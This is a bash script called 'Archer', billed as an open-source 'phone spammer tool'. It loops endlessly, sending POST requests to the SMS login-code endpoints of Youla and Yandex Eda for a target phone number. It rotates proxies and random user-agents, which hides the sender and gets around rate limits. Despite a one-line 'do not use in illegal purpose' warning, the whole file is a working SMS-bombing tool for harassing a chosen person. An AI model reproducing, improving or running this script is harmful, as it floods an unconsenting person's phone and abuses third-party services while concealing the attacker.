#!/usr/bin/bash

. ./colors.sh

internet_state=$(wget -q --spider https://duckduckgo.com)
ip=$(curl -s eth0.me)

function help() {
    echo -e "${White}Welcome to ${On_Red}Archer - phone spammer tool.${Color_Off}"
    echo -e "${White}${On_Red}Archer${Color_Off}${White} - opensource phone stress test tool."
    echo -e "${White}${URed}Do not use in illegal purpose!${Color_Off}"
    echo ""
    echo -e "${White}Usage:./archer.sh -[option] <value>"
    echo ""
    echo -e "       Options: -h - Display this text again."
    echo -e "                -p - Enter target phone number."
    echo -e "                -x - Use given http proxy list."
    echo ""
}

function banner() {
    echo -e "${Green}░█████╗░██████╗░░█████╗░██╗░░██╗███████╗██████╗░"
    echo -e "██╔══██╗██╔══██╗██╔══██╗██║░░██║██╔════╝██╔══██╗"
    echo -e "███████║██████╔╝██║░░╚═╝███████║█████╗░░██████╔╝"
    echo -e "██╔══██║██╔══██╗██║░░██╗██╔══██║██╔══╝░░██╔══██╗"
    echo -e "██║░░██║██║░░██║╚█████╔╝██║░░██║███████╗██║░░██║"
    echo -e "╚═╝░░╚═╝╚═╝░░╚═╝░╚════╝░╚═╝░░╚═╝╚══════╝╚═╝░░╚═╝"
    echo -e "+----------------------------------------------+"
    echo -e "   ${BRed} Open source phone spam tool ${Green}                 "
    echo -e "                                 v0.2           "
    echo -e "+----------------------------------------------+${Color_Off}"
    echo ""
}

while getopts ":hp:x:" option ; do
    case $option in
        h) help
             exit;;
        p) phonenumber=$OPTARG;;
        x) proxy_list=$OPTARG;;
    esac
done

#get random user-agent
function get_useragent() {
    useragent=$(shuf -n 1 user-agents.txt)
}
#get random proxy
function get_proxy() {
    proxy=$(shuf -n 1 $proxy_list)
}

#youla
function youla() {
    if [ -n "$proxy_list" ]; then
        get_proxy
        if curl -m 10 -s --proxy1.0 $proxy https://eth0.me -o /dev/null -w "%{http_code}" | grep -q "200"; then
            response=$(curl -m 10 -s --proxy1.0 $proxy --user-agent $useragent -X POST https://youla.ru/web-api/auth/request_code --data-urlencode phone="$phonenumber")
            if [[ $? == 0 ]]; then
		echo -e "${BWhite}Proxy: $proxy${Color_Off}"
                echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Youla${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Green}Request sent.${Color_Off}"
            else
                echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Youla${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Red}Error!${Color_Off}"
            fi
        else
            echo -e "${Red}Bad proxy! $proxy${Color_Off}"
        fi
    else
        response=$(curl -m 10 -s --user-agent $useragent -X POST https://youla.ru/web-api/auth/request_code --data-urlencode phone="$phonenumber")
        if [[ $? == 0 ]]; then
            echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Youla${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Green}Request sent.${Color_Off}"
        else
            echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Youla${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Red}Error!${Color_Off}"
        fi
    fi
}

#yandex eda
function yandexeda() {
    if [ -n "$proxy_list" ]; then
        get_proxy
        if curl -m 10 -s --proxy1.0 $proxy https://eth0.me -o /dev/null -w "%{http_code}" | grep -q "200"; then
            response=$(curl -m 10 -s --proxy1.0 $proxy --user-agent $useragent -X POST https://eda.yandex/api/v1/user/request_authentication_code --data-urlencode phone="$phonenumber")
            if [[ $? == 0 ]]; then
		echo -e "${BWhite}Proxy: $proxy${Color_Off}"
                echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Yandex Eda${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Green}Request sent.${Color_Off}"
            else
                echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Yandex Eda${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Red}Error!${Color_Off}"
            fi
        else
            echo -e "${Red}Bad proxy! $proxy${Color_Off}"
        fi
    else
        response=$(curl -m 10 -s --user-agent $useragent -X POST https://eda.yandex/api/v1/user/request_authentication_code --data-urlencode phone="$phonenumber")
        if [[ $? == 0 ]]; then
            echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Yandex Eda${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Green}Request sent.${Color_Off}"
        else
            echo -e "${White}${On_Green}Service:${Color_Off}${White}${On_Red}Yandex Eda${Color_Off} ${Green}|${Color_Off} ${White}Status:${Color_Off} ${Red}Error!${Color_Off}"
        fi
    fi
}

if [ -z "$phonenumber" ]; then
    help
    exit
fi

if [ -z "$proxy" ] && [ -z "$proxy_list" ]; then
    # no proxy or proxy list, use curl without proxy
    proxy=""
fi

if [[ $internet_state -eq 0 ]]; then
    rm -rf 1
    banner
    echo -n -e "${White}${On_Green}User: ${White}${On_Red}" ; whoami
    echo -e "${White}${On_Green}Your IP:${White}${On_Red} $ip${Color_Off}"
    echo -e "${Green}+----------------------------------------------+"
    echo -e "${White}${On_Green}Target phone number: ${White}${On_Red}$phonenumber${Color_Off}"
    echo -e "${Red}Attacking...${Color_Off}"
    echo -e "${Red}Ctrl+C to stop${Color_Off}"
    echo -e "${Green}+----------------------------------------------+${Color_Off}"
    echo -e "${White}The response “Request sent” does not mean that the message has arrived." 
    echo -e "It means that the service is working and has sent a positive response.${Color_Off}"
    echo -e "${Green}+----------------------------------------------+${Color_off}"

    for ((;;)) ; do
        youla
        yandexeda
    done
else
    echo -e "${Red}Network error!"
    exit 1
fi
